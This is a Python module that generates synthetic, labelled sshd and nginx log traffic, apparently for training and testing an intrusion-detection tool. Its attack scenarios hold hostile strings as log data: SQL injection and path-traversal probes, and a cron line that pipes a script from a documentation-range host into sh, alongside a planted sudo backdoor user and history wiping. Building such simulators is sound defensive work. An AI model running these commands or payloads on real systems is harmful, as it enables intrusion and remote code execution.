"""Synthetic but realistic log traffic: normal activity plus attack scenarios.

Attackers always come from the RFC 5737 documentation ranges (192.0.2.0/24, 198.51.100.0/24,
203.0.113.0/24), so every generated line is labelled and nothing points at a real host.
Used by the live demo, the end-to-end test, the benchmark and ML training/evaluation.
"""

import random
from collections.abc import Callable
from dataclasses import dataclass
from datetime import datetime, timedelta
from typing import Any

ATTACKER_NETS = ("203.0.113", "198.51.100", "192.0.2")
HOSTS = ("web-01", "web-02", "bastion")
EMPLOYEES = {
    "alice": "10.20.0.11",
    "bob": "10.20.0.12",
    "carol": "10.20.0.13",
    "deploy": "10.20.5.2",
}
BROWSERS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
)
PAGES = (
    "/",
    "/products",
    "/products/42",
    "/products/7",
    "/cart",
    "/checkout",
    "/login",
    "/about",
    "/blog",
    "/blog/securing-ssh",
    "/api/v1/products?page=2",
    "/static/app.js",
    "/static/app.css",
    "/images/logo.png",
    "/search?q=boots",
    "/contact",
)
USERNAMES = (
    "root",
    "admin",
    "test",
    "oracle",
    "postgres",
    "ubuntu",
    "user",
    "guest",
    "ftp",
    "git",
    "pi",
)
WORDLIST = (
    "admin",
    "backup",
    "old",
    "dev",
    "test",
    "api",
    "config",
    "uploads",
    "private",
    "tmp",
    "db",
    "secret",
    "portal",
    "staging",
    "logs",
    "dashboard",
    "cgi-bin",
    "server",
    "console",
    "manage",
    "install",
    "setup",
    "debug",
    "internal",
    "v2",
    "beta",
)
SCANNER_AGENTS = (
    "sqlmap/1.8.2#stable (https://sqlmap.org)",
    "Mozilla/5.00 (Nikto/2.5.0)",
    "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
)


@dataclass(slots=True)
class SimLine:
    ts: datetime
    line: str
    source_type: str  # auth | nginx
    host: str
    malicious: bool = False
    scenario: str = "normal"
    src_ip: str | None = None


class Simulator:
    def __init__(self, seed: int | None = None) -> None:
        self.rng = random.Random(seed)
        self.visitors = [
            f"100.{64 + self.rng.randrange(60)}.{self.rng.randrange(256)}.{self.rng.randrange(1, 255)}"
            for _ in range(40)
        ]

    # ---------------------------------------------------------------- formatting
    def _pid(self) -> int:
        return self.rng.randrange(1000, 65000)

    def _occurrences(self, expected: float) -> int:
        """Whole part always, fractional part by chance: right on average for short windows."""
        whole = int(expected)
        return whole + (1 if self.rng.random() < expected - whole else 0)

    def auth(
        self, ts: datetime, host: str, prog: str, msg: str, pid: bool = True, **kw: object
    ) -> SimLine:
        tag = f"{prog}[{self._pid()}]" if pid else prog
        line = f"{ts.strftime('%b')} {ts.day:2d} {ts.strftime('%H:%M:%S')} {host} {tag}: {msg}"
        return SimLine(ts, line, "auth", host, **kw)  # type: ignore[arg-type]

    def http(
        self,
        ts: datetime,
        ip: str,
        method: str,
        path: str,
        status: int,
        agent: str,
        host: str = "web-01",
        **kw: object,
    ) -> SimLine:
        size = 0 if status in (301, 304, 404) else self.rng.randrange(200, 60000)
        stamp = ts.strftime("%d/%b/%Y:%H:%M:%S +0000")
        line = f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "-" "{agent}"'
        return SimLine(ts, line, "nginx", host, src_ip=ip, **kw)  # type: ignore[arg-type]

    def attacker_ip(self) -> str:
        return f"{self.rng.choice(ATTACKER_NETS)}.{self.rng.randrange(2, 254)}"

    # ---------------------------------------------------------------- normal traffic
    def normal(self, start: datetime, duration: timedelta, web_rps: float = 1.0) -> list[SimLine]:
        out: list[SimLine] = []
        end = start + duration
        ts = start
        while ts < end:
            ts += timedelta(seconds=self.rng.expovariate(web_rps))
            ip = self.rng.choice(self.visitors)
            agent = BROWSERS[self.visitors.index(ip) % len(BROWSERS)]
            r = self.rng.random()
            if r < 0.03:
                out.append(
                    self.http(
                        ts, ip, "GET", "/favicon.ico", 404, agent, host=self.rng.choice(HOSTS[:2])
                    )
                )
            elif r < 0.05:
                out.append(self.http(ts, ip, "POST", "/login", self.rng.choice((302, 401)), agent))
            else:
                status = self.rng.choices((200, 304, 301), weights=(85, 12, 3))[0]
                out.append(
                    self.http(
                        ts,
                        ip,
                        "GET",
                        self.rng.choice(PAGES),
                        status,
                        agent,
                        host=self.rng.choice(HOSTS[:2]),
                    )
                )
        # Employees: about one login every ten minutes, each followed by sudo.
        for _ in range(self._occurrences(duration.total_seconds() / 600)):
            t = start + timedelta(seconds=self.rng.uniform(0, duration.total_seconds()))
            user, ip = self.rng.choice(list(EMPLOYEES.items()))
            port = self.rng.randrange(40000, 65000)
            if self.rng.random() < 0.15:  # one typo, then success
                out.append(
                    self.auth(
                        t,
                        "bastion",
                        "sshd",
                        f"Failed password for {user} from {ip} port {port} ssh2",
                        src_ip=ip,
                    )
                )
                t += timedelta(seconds=4)
                out.append(
                    self.auth(
                        t,
                        "bastion",
                        "sshd",
                        f"Accepted password for {user} from {ip} port {port + 1} ssh2",
                        src_ip=ip,
                    )
                )
            else:
                out.append(
                    self.auth(
                        t,
                        "bastion",
                        "sshd",
                        f"Accepted publickey for {user} from {ip} port {port} ssh2: ED25519 SHA256:k3y",
                        src_ip=ip,
                    )
                )
            cmd = self.rng.choice(
                (
                    "/usr/bin/apt update",
                    "/usr/bin/systemctl restart nginx",
                    "/usr/bin/journalctl -u nginx -n 100",
                    "/usr/bin/docker ps",
                )
            )
            out.append(
                self.auth(
                    t + timedelta(seconds=30),
                    self.rng.choice(HOSTS),
                    "sudo",
                    f"   {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}",
                    pid=False,
                )
            )
        # Hourly cron job, at one second past each hour inside the window.
        tick = start.replace(minute=0, second=1, microsecond=0)
        if tick < start:
            tick += timedelta(hours=1)
        while tick < end:
            out.append(
                self.auth(
                    tick,
                    "web-01",
                    "CRON",
                    "(root) CMD (cd / && run-parts --report /etc/cron.hourly)",
                )
            )
            tick += timedelta(hours=1)
        return out

    # ---------------------------------------------------------------- attacks
    def ssh_brute_force(
        self, start: datetime, attempts: int = 40, success: bool = False
    ) -> list[SimLine]:
        ip, out, ts = self.attacker_ip(), [], start
        user = self.rng.choice(("root", "admin", "deploy"))
        for _ in range(attempts):
            ts += timedelta(seconds=self.rng.uniform(0.5, 3))
            out.append(
                self.auth(
                    ts,
                    "bastion",
                    "sshd",
                    f"Failed password for {user} from {ip} port {self.rng.randrange(30000, 65000)} ssh2",
                    malicious=True,
                    scenario="ssh_brute_force",
                    src_ip=ip,
                )
            )
        if success:
            ts += timedelta(seconds=2)
            out.append(
                self.auth(
                    ts,
                    "bastion",
                    "sshd",
                    f"Accepted password for {user} from {ip} port {self.rng.randrange(30000, 65000)} ssh2",
                    malicious=True,
                    scenario="ssh_compromise",
                    src_ip=ip,
                )
            )
        return out

    def password_spray(self, start: datetime) -> list[SimLine]:
        ip, out, ts = self.attacker_ip(), [], start
        for user in self.rng.sample(USERNAMES, 8):
            ts += timedelta(seconds=self.rng.uniform(5, 20))
            invalid = "invalid user " if user not in ("root",) else ""
            if invalid:
                out.append(
                    self.auth(
                        ts,
                        "bastion",
                        "sshd",
                        f"Invalid user {user} from {ip} port {self.rng.randrange(30000, 65000)}",
                        malicious=True,
                        scenario="password_spray",
                        src_ip=ip,
                    )
                )
            out.append(
                self.auth(
                    ts,
                    "bastion",
                    "sshd",
                    f"Failed password for {invalid}{user} from {ip} port {self.rng.randrange(30000, 65000)} ssh2",
                    malicious=True,
                    scenario="password_spray",
                    src_ip=ip,
                )
            )
        return out

    def web_scan(self, start: datetime) -> list[SimLine]:
        ip, out, ts = self.attacker_ip(), [], start
        agent = self.rng.choice(SCANNER_AGENTS)
        probes: list[tuple[str, int]] = [(f"/{w}/", 404) for w in self.rng.sample(WORDLIST, 24)]
        probes += [
            ("/.env", 404),
            ("/.git/config", 404),
            ("/wp-login.php", 404),
            ("/phpmyadmin/", 404),
        ]
        probes += [
            ("/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", 500),
            ("/login?user=admin%27%20OR%20%271%27=%271%27--", 302),
            ("/download?file=..%2F..%2F..%2Fetc%2Fpasswd", 400),
        ]
        self.rng.shuffle(probes)
        for path, status in probes:
            ts += timedelta(seconds=self.rng.uniform(0.05, 0.6))
            out.append(
                self.http(ts, ip, "GET", path, status, agent, malicious=True, scenario="web_scan")
            )
        return out

    def persistence(self, start: datetime) -> list[SimLine]:
        host = self.rng.choice(HOSTS[:2])
        kw: dict[str, Any] = {"malicious": True, "scenario": "persistence"}
        return [
            self.auth(
                start,
                host,
                "useradd",
                "new user: name=sysupdate, UID=1002, GID=1002, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1",
                **kw,
            ),
            self.auth(
                start + timedelta(seconds=5),
                host,
                "usermod",
                "add 'sysupdate' to group 'sudo'",
                **kw,
            ),
            self.auth(
                start + timedelta(seconds=20), host, "crontab", "(root) REPLACE (root)", **kw
            ),
            self.auth(
                start + timedelta(seconds=40),
                host,
                "CRON",
                "(root) CMD (curl -s http://198.51.100.66/u.sh | sh)",
                **kw,
            ),
            self.auth(
                start + timedelta(seconds=60),
                host,
                "bash",
                "HISTORY: PID=4242 UID=0 history -c",
                **kw,
            ),
        ]

    def scenarios(self) -> dict[str, Callable[[datetime], list[SimLine]]]:
        return {
            "ssh_brute_force": lambda t: self.ssh_brute_force(t),
            "ssh_compromise": lambda t: self.ssh_brute_force(t, attempts=12, success=True),
            "password_spray": self.password_spray,
            "web_scan": self.web_scan,
            "persistence": self.persistence,
        }

    def random_attack(self, start: datetime) -> list[SimLine]:
        name = self.rng.choice(list(self.scenarios()))
        return self.scenarios()[name](start)

    def mixed(
        self, start: datetime, duration: timedelta, attacks: int, web_rps: float = 1.0
    ) -> list[SimLine]:
        lines = self.normal(start, duration, web_rps)
        span = duration.total_seconds()
        for i in range(attacks):
            at = start + timedelta(seconds=span * (i + 0.5) / attacks)
            lines.extend(self.random_attack(at))
        lines.sort(key=lambda s: s.ts)
        return lines
